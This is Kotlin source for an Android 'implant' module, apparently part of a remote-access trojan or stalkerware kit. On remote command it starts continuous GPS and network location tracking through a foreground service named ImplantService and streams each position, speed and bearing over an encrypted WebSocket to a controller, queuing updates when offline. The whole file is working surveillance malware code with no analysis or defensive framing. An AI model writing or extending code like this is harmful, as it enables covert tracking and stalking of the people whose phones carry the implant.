package com.platform.agent.modules

import android.annotation.SuppressLint
import android.content.Context
import android.content.pm.ServiceInfo
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.os.Bundle
import android.os.Looper
import com.platform.agent.core.Logx
import com.platform.agent.net.WsClient
import com.platform.agent.service.ImplantService
import com.platform.agent.service.TaskQueueStore
import org.json.JSONArray
import org.json.JSONObject
import java.util.concurrent.atomic.AtomicBoolean

object LocationContinuousModule : ImplantModule {
    override val commandName = "location_continuous"

    private val tracking = AtomicBoolean(false)
    private var locationManager: LocationManager? = null
    private var listener: LocationListener? = null

    @SuppressLint("MissingPermission")
    override fun execute(context: Context, params: JSONObject): JSONObject {

        ModulePermissions.requireLocation(context, autoPrompt = params.optBoolean("auto_prompt_permission", true)) { try { execute(context, params) } catch (_: Exception) {} }?.let { return it }
        val start = params.optBoolean("start", true)
        if (!start) {
            stopTracking()
            return JSONObject().put("ok", true).put("tracking", false)
        }

        val intervalMs = params.optLong("interval_ms", 10_000L).coerceIn(1000L, 300_000L)
        val minDistanceM = params.optDouble("min_distance_m", 5.0).coerceIn(0.0, 1000.0).toFloat()

        stopTracking()

        val lm = context.getSystemService(Context.LOCATION_SERVICE) as? LocationManager
            ?: return JSONObject().put("ok", false).put("error", "location_manager_unavailable")

        val activeProviders = listOf(
            LocationManager.GPS_PROVIDER,
            LocationManager.NETWORK_PROVIDER
        ).filter { provider ->
            try {
                lm.allProviders.contains(provider) && lm.isProviderEnabled(provider)
            } catch (_: Exception) {
                false
            }
        }

        if (activeProviders.isEmpty()) {
            return JSONObject().put("ok", false).put("error", "no_active_location_provider")
        }

        val appCtx = context.applicationContext
        val locListener = object : LocationListener {
            override fun onLocationChanged(loc: Location) {
                if (!tracking.get()) return
                LocationModule.remember(loc)
                val payload = JSONObject()
                    .put("type", "location_update")
                    .put("provider", loc.provider ?: "unknown")
                    .put("latitude", loc.latitude)
                    .put("longitude", loc.longitude)
                    .put("accuracy_m", loc.accuracy)
                    .put("altitude_m", loc.altitude)
                    .put("speed_mps", loc.speed)
                    .put("bearing_deg", loc.bearing)
                    .put("time", loc.time)
                val sent = WsClient.current()?.sendEncryptedEvent(
                    "location_update",
                    payload.toString().toByteArray(Charsets.UTF_8),
                    "application/json"
                ) ?: false
                if (!sent) {
                    TaskQueueStore.enqueue(appCtx, payload)
                }
            }

            @Deprecated("Deprecated in Android")
            override fun onStatusChanged(provider: String?, status: Int, extras: Bundle?) = Unit
            override fun onProviderEnabled(provider: String) = Unit
            override fun onProviderDisabled(provider: String) = Unit
        }

        return try {
            ImplantService.instance?.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION)
            tracking.set(true)
            locationManager = lm
            listener = locListener
            for (provider in activeProviders) {
                lm.requestLocationUpdates(provider, intervalMs, minDistanceM, locListener, Looper.getMainLooper())
            }
            JSONObject()
                .put("ok", true)
                .put("tracking", true)
                .put("interval_ms", intervalMs)
                .put("min_distance_m", minDistanceM)
                .put("providers", JSONArray(activeProviders))
        } catch (ex: Exception) {
            Logx.e("LocationContinuousModule", "Failed to start continuous location", ex)
            stopTracking()
            JSONObject().put("ok", false).put("error", ex.message ?: "location_tracking_failed")
        }
    }

    private fun stopTracking() {
        tracking.set(false)
        val lm = locationManager
        val l = listener
        if (lm != null && l != null) {
            try {
                lm.removeUpdates(l)
            } catch (_: Exception) {
            }
        }
        locationManager = null
        listener = null
        ImplantService.instance?.releaseFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION)
    }
}
